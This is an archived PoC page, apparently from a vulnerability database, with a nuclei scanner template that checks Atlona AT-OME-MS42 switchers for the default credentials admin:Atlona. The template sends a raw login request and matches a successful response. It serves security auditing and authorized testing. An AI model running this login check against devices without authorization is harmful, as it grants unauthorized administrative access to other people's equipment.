---
title: 'atlona-default-login: Atlona AT-OME-MS42 - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Atlona AT-OME-MS42
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/atlona/atlona-default-login.yaml
biupoc_url: https://poc.biu.life/ti/gz86qHupd6gv-2tH13QkyUKlX6Luui09o8B9FJPumZ-kIzCGsSZQz_CKu_zfgFFWD56bQa1wUXELZTRuh7SUHzUjLAb9HRI
references:
- https://atlona.com/pdf/manuals/AT-OME-MS42_G.pdf
- https://support.atlona.com/hc/en-us/articles/1260803179929-What-s-the-password-Web-UI-Login
- https://atlona.com/pdf/manuals/AT-OME-MS42.pdf
- https://devicebase.net/en/atlona-at-ome-ms42/questions/default-access-data/6yc
- https://www.barco.com/en/support/knowledge-base/10479-clickshare-ucc-atlona-at-ome-ms42-kit-integration-with-cx-50-gen2-roomcompute-setup
- https://atlona.com/product/ome-ms42/
- https://atlona.com/pdf/manuals/AT-OME-MS42-HDBT.pdf
---

# atlona-default-login: Atlona AT-OME-MS42 - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/gz86qHupd6gv-2tH13QkyUKlX6Luui09o8B9FJPumZ-kIzCGsSZQz_CKu_zfgFFWD56bQa1wUXELZTRuh7SUHzUjLAb9HRI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Atlona AT-OME-MS42
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The Atlona AT-OME-MS42, a 4x2 matrix switcher supporting HDMI, USB-C, and DisplayPort inputs, is accessible via a built-in web management interface. By default, this interface uses the factory-set credentials admin:Atlona. If left unchanged, attackers could gain unauthorized administrative access to the device, potentially allowing them to alter configurations, disrupt AV switching, or pivot further into the network.

## PoC

```yaml
id: atlona-default-login

info:
  name: Atlona AT-OME-MS42 - Default Login
  author: matejsmycka
  severity: high
  description: |
    The Atlona AT-OME-MS42, a 4x2 matrix switcher supporting HDMI, USB-C, and DisplayPort inputs, is accessible via a built-in web management interface. By default, this interface uses the factory-set credentials admin:Atlona. If left unchanged, attackers could gain unauthorized administrative access to the device, potentially allowing them to alter configurations, disrupt AV switching, or pivot further into the network.
  reference:
    - https://atlona.com/pdf/manuals/AT-OME-MS42_G.pdf
  tags: atlona,default-login,vuln

http:
  - raw:
      - |
        POST /cgi-bin/login.cgi?ssid={{base64('admin:Atlona')}} HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic undefined
        X-Requested-With: XMLHttpRequest
        Accept: application/json, text/javascript, */*; q=0.01
        Content-Type: application/json
        Cookie: SSID=

    matchers:
      - type: dsl
        dsl:
          - 'contains(body, "Login Success!")'
          - 'contains(content_type, "application/json")'
          - 'status_code == 200'
        condition: and
# digest: 4a0a0047304502207774350e044effdc5816f9882560b1d206d215ea4660d75ebe52b30d722a1ed3022100e551735669e5ad302c4d563b5147f033141393f2f327b92e6a3071f980e175ee:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_atlona-default-login-atlona-at-ome-ms42-default-login.yaml`](../../pocs/2025/2025_atlona-default-login-atlona-at-ome-ms42-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/atlona/atlona-default-login.yaml
- https://atlona.com/pdf/manuals/AT-OME-MS42_G.pdf
- https://support.atlona.com/hc/en-us/articles/1260803179929-What-s-the-password-Web-UI-Login
- https://atlona.com/pdf/manuals/AT-OME-MS42.pdf
- https://devicebase.net/en/atlona-at-ome-ms42/questions/default-access-data/6yc
- https://www.barco.com/en/support/knowledge-base/10479-clickshare-ucc-atlona-at-ome-ms42-kit-integration-with-cx-50-gen2-roomcompute-setup
- https://atlona.com/product/ome-ms42/
- https://atlona.com/pdf/manuals/AT-OME-MS42-HDBT.pdf
